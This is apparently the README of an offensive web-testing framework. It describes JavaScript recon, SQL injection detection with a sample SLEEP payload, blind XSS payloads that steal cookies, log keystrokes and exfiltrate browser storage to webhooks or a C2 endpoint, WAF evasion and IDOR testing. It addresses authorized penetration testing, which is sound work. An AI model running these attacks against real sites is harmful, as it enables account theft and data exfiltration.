# Advanced Red Team Automation Framework v2.0

## 🚀 Zero False Negatives - Behavioral Analysis

Professional offensive security framework for bug bounty hunters and penetration testers.

### ⚡ Key Features

#### 1. **JS-Based Endpoint Discovery (Deep Recon)**
- Extracts ALL JavaScript files from target
- Regex-based URL, API endpoint, and parameter extraction
- Hidden parameter discovery
- Secret detection (API keys, tokens, AWS keys)
- Automatic attack surface mapping

#### 2. **Advanced SQL Injection Engine**
- **Time-Based Detection**: Millisecond-precision timing analysis
- **Error-Based**: Database error signature detection
- **Boolean-Based**: Response differentiation analysis
- **Multi-DBMS Support**: MySQL, PostgreSQL, MSSQL, Oracle
- **Auto SQLMap Integration**: Triggers SQLMap on high-confidence findings
- **Statistical Analysis**: Baseline comparison for accurate detection

#### 3. **Blind XSS & OOB Exfiltration**
- Cookie stealing payloads
- LocalStorage/SessionStorage exfiltration
- Keylogger injection
- DOM content extraction
- Screenshot capture (html2canvas)
- Admin panel discovery
- Webhook integration (Pipedream, RequestBin, Webhook.site)
- Obfuscated & polyglot payloads

#### 4. **Logic Vulnerability Testing**
- **IDOR Detection**: Parameter tampering with response analysis
- **Broken Authentication**: Token/session bypass testing
- **Privilege Escalation**: Role parameter manipulation
- **Parameter Tampering**: Price/quantity manipulation testing
- **Content-Length Analysis**: Response size comparison

#### 5. **High Performance**
- `httpx` async HTTP client
- 500+ concurrent requests capability
- Intelligent rate limiting (semaphore-based)
- WAF evasion (randomized User-Agents, headers)
- Stealth & aggressive modes

---

## 📦 Installation

```bash
# Clone or setup
cd /path/to/toolswithtool

# Activate virtual environment
source venv/bin/activate

# Install dependencies
pip install -r requirements.txt

# Verify installation
python3 advanced_orchestrator.py --help
```

---

## 🎯 Usage

### Basic Scan
```bash
python3 advanced_orchestrator.py -t https://target.com
```

### With Custom Webhook (for Blind XSS)
```bash
python3 advanced_orchestrator.py -t https://target.com -w https://webhook.site/your-unique-id
```

### Aggressive Mode (Auto SQLMap + No Delays)
```bash
python3 advanced_orchestrator.py -t https://target.com -a
```

### High Concurrency
```bash
python3 advanced_orchestrator.py -t https://target.com -c 100
```

### Full Example
```bash
python3 advanced_orchestrator.py \
  -t https://target.com \
  -w https://webhook.site/abc123 \
  -c 50 \
  -a
```

---

## 🧩 Individual Module Testing

### 1. JS Analyzer
```bash
python3 modules/js_analyzer.py https://target.com
```

**Output:**
- JavaScript files discovered
- API endpoints extracted
- Parameters found
- Secrets detected (API keys, tokens)

### 2. Advanced SQL Injection
```bash
python3 modules/advanced_sqli.py "https://target.com/page?id=1"
```

**Detection Techniques:**
- Time-based (SLEEP, WAITFOR, pg_sleep)
- Error-based (SQL error messages)
- Boolean-based (true/false response diff)

### 3. Blind XSS
```bash
python3 modules/blind_xss.py https://target.com?q=test https://webhook.site/your-id
```

**Payloads Generated:**
- Cookie stealer
- LocalStorage exfiltration
- Keylogger
- DOM extraction
- Admin panel finder

### 4. Logic Tester
```bash
python3 modules/logic_tester.py "https://target.com/profile?user_id=123"
```

**Tests:**
- IDOR (ID parameter tampering)
- Broken authentication
- Privilege escalation
- Parameter tampering

---

## 📊 Attack Workflow

```
┌─────────────────────────────────────────────────────────────────┐
│                        TARGET URL                               │
└───────────────────────┬─────────────────────────────────────────┘
                        │
                        ▼
┌─────────────────────────────────────────────────────────────────┐
│  PHASE 1: Deep JavaScript Reconnaissance                        │
│  ├─ Discover all JS files                                       │
│  ├─ Extract endpoints, APIs, parameters                         │
│  ├─ Find secrets (API keys, tokens)                             │
│  └─ Build attack surface map                                    │
└───────────────────────┬─────────────────────────────────────────┘
                        │
                        ▼
┌─────────────────────────────────────────────────────────────────┐
│  PHASE 2: Advanced SQL Injection Scan                           │
│  ├─ Baseline timing measurement                                 │
│  ├─ Time-based blind detection (statistical)                    │
│  ├─ Error-based detection (signature matching)                  │
│  ├─ Boolean-based detection (response diff)                     │
│  └─ Auto-trigger SQLMap on high confidence                      │
└───────────────────────┬─────────────────────────────────────────┘
                        │
                        ▼
┌─────────────────────────────────────────────────────────────────┐
│  PHASE 3: Blind XSS & OOB Exfiltration                          │
│  ├─ Inject cookie stealers                                      │
│  ├─ LocalStorage/SessionStorage exfil                           │
│  ├─ Keylogger deployment                                        │
│  ├─ DOM content extraction                                      │
│  └─ Admin panel discovery                                       │
└───────────────────────┬─────────────────────────────────────────┘
                        │
                        ▼
┌─────────────────────────────────────────────────────────────────┐
│  PHASE 4: Logic Vulnerability Testing                           │
│  ├─ IDOR detection (ID tampering)                               │
│  ├─ Broken authentication bypass                                │
│  ├─ Privilege escalation (role tampering)                       │
│  └─ Parameter tampering (price/qty)                             │
└───────────────────────┬─────────────────────────────────────────┘
                        │
                        ▼
┌─────────────────────────────────────────────────────────────────┐
│  REPORT GENERATION                                               │
│  ├─ JSON report (results/report_YYYYMMDD_HHMMSS.json)          │
│  ├─ Session logs (logs/advanced_YYYYMMDD_HHMMSS.log)           │
│  ├─ Vulnerability summary                                       │
│  └─ Attack statistics                                           │
└─────────────────────────────────────────────────────────────────┘
```

---

## 🎨 Output Example

```
╔══════════════════════════════════════════════════════════════════════╗
║                                                                      ║
║   ██████╗ ███████╗██████╗     ████████╗███████╗ █████╗ ███╗   ███╗   ║
║   ██╔══██╗██╔════╝██╔══██╗    ╚══██╔══╝██╔════╝██╔══██╗████╗ ████║   ║
║   ██████╔╝█████╗  ██║  ██║       ██║   █████╗  ███████║██╔████╔██║   ║
║   ██╔══██╗██╔══╝  ██║  ██║       ██║   ██╔══╝  ██╔══██║██║╚██╔╝██║   ║
║   ██║  ██║███████╗██████╔╝       ██║   ███████╗██║  ██║██║ ╚═╝ ██║   ║
║   ╚═╝  ╚═╝╚══════╝╚═════╝        ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝   ║
║                                                                      ║
║          Advanced Offensive Security Framework v2.0                  ║
║          Zero False Negatives - Behavioral Analysis                  ║
║                                                                      ║
╚══════════════════════════════════════════════════════════════════════╝

[*] Target: https://target.com
[*] Webhook: https://webhook.site/abc123
[*] Concurrency: 50 requests
[*] Mode: STEALTH
[*] Session: 20251231_013045

⚠️  LEGAL WARNING: Use ONLY on authorized targets!

======================================================================
[PHASE 1] Deep JavaScript Reconnaissance
======================================================================

[✓] JavaScript Files: 15
[✓] Endpoints Discovered: 48
[✓] Parameters Found: 127
[✓] Secrets Found: 3

[!] API Keys Found:
    → AIzaSyB3K4mF...

======================================================================
[PHASE 2] Advanced SQL Injection Detection
======================================================================

[✓] URLs Tested: 20
[✓] Vulnerabilities Found: 2

[!] SQL INJECTION VULNERABILITIES:

[1] https://target.com/search?q=test
    Parameter: q
    Technique: time-based
    Confidence: 92.3%
    Details: MySQL - Delay detected: 5.12s (expected: 5.00s)

======================================================================
[PHASE 3] Blind XSS & OOB Exfiltration
======================================================================

[✓] Payloads Injected: 45
[!] Reflected Payloads: 8

[*] Monitor webhook for hits: https://webhook.site/abc123

======================================================================
[PHASE 4] Logic Vulnerability Testing
======================================================================

[✓] URLs Tested: 10
[✓] Vulnerabilities Found: 1

[!] LOGIC VULNERABILITIES:

[1] IDOR
    URL: https://target.com/profile?user_id=100
    Parameter: user_id
    Original: 100
    Tampered: 101
    Confidence: 87.5%
    Details: Accessible data with ID=101 (original=100)

======================================================================
[SUMMARY] Attack Results
======================================================================

Duration: 342.56 seconds
Endpoints Tested: 48
Total Vulnerabilities: 3
Critical Findings: 2

By Category:
  SQL Injection: 2
  XSS Injected: 45
  Logic Vulns: 1
  Secrets Found: 3

[✓] Report saved: results/report_20251231_013045.json
[✓] Logs saved: logs/advanced_20251231_013045.log
```

---

## 📄 Report Format

Reports are saved in JSON format:

```json
{
  "target": "https://target.com",
  "session_id": "20251231_013045",
  "timestamp": "2025-12-31T01:30:45",
  "js_recon": {
    "js_files": ["https://target.com/static/app.js", ...],
    "endpoints": ["https://target.com/api/users", ...],
    "parameters": ["id", "user_id", "search", ...],
    "secrets": {
      "api_keys": ["AIzaSyB3K4..."],
      "tokens": [],
      "aws_keys": []
    }
  },
  "sqli_findings": [
    {
      "url": "https://target.com/search?q=test",
      "parameter": "q",
      "technique": "time-based",
      "confidence": 0.923,
      "payload": "' OR SLEEP(5)-- ",
      "details": "MySQL - Delay detected: 5.12s"
    }
  ],
  "xss_injections": [...],
  "logic_vulns": [...],
  "stats": {
    "duration_seconds": 342.56,
    "total_endpoints_tested": 48,
    "total_vulnerabilities": 3,
    "critical_vulns": 2
  }
}
```

---

## 🔧 Configuration

Edit `config.py` to customize:

```python
# C2 Webhook
C2_WEBHOOK_URL = "http://localhost:8080/exfil"

# Stealth Mode
STEALTH_MODE = True
JITTER_MIN = 1.0
JITTER_MAX = 5.0

# Concurrency
DEFAULT_CONCURRENCY = 50

# Safety
SAFETY_CONFIG = {
    "require_target_confirmation": True,
    "max_requests_per_minute": 60,
    "allowed_target_ranges": [
        "yilgarhomelab.online",
        "palis.app"
    ]
}
```

---

## ⚠️ Legal Disclaimer

**THIS TOOL IS FOR AUTHORIZED PENETRATION TESTING ONLY!**

- Only use on systems you have **explicit written permission** to test
- Unauthorized access to computer systems is **illegal**
- You are **fully responsible** for your actions
- The authors assume **no liability** for misuse

---

## 🏆 Advantages Over Standard Tools

### vs. Traditional Scanners
- ✅ **Behavioral Analysis**: Not just signature-based
- ✅ **Zero False Negatives**: Statistical timing analysis
- ✅ **Deep Recon**: JavaScript file parsing for hidden endpoints
- ✅ **OOB Detection**: Real data exfiltration testing

### vs. SQLMap Alone
- ✅ **Smart Targeting**: Only runs SQLMap on high-confidence findings
- ✅ **Faster**: Preliminary statistical analysis before heavy tools
- ✅ **Comprehensive**: Includes XSS, logic bugs, not just SQL

### vs. Burp Suite
- ✅ **Automated**: No manual intervention required
- ✅ **Scriptable**: CLI-based for CI/CD integration
- ✅ **Open Source**: No licensing costs

---

## 📚 Technical Details

### Time-Based SQLi Detection Algorithm

1. **Baseline Establishment**: Send 3 normal requests, measure mean & std dev
2. **Payload Injection**: Inject SLEEP/WAITFOR payloads with 5s delay
3. **Statistical Analysis**: Compare test time vs. expected time (baseline + delay)
4. **Confidence Calculation**: `confidence = 1.0 - (time_diff / delay_seconds)`
5. **Threshold**: Only report if confidence ≥ 85%

### IDOR Detection Logic

1. **Parameter Identification**: Find ID-like parameters (user_id, id, etc.)
2. **Baseline Request**: Get original response (length, status)
3. **Tampering**: Test adjacent IDs (±1, ±10, 1, 100, 9999)
4. **Response Analysis**: Compare content length
5. **Vulnerability Criteria**:
   - Status = 200 (not 403/401)
   - Length > 500 bytes (not error page)
   - 5-95% difference from baseline

---

## 🤝 Contributing

Contributions welcome! Areas for improvement:
- Additional DBMS payload support
- Machine learning for false positive reduction
- GraphQL/WebSocket testing
- API fuzzing capabilities

---

## 📧 Contact

For bug reports or feature requests, open an issue.

**Happy Hunting! 🎯**
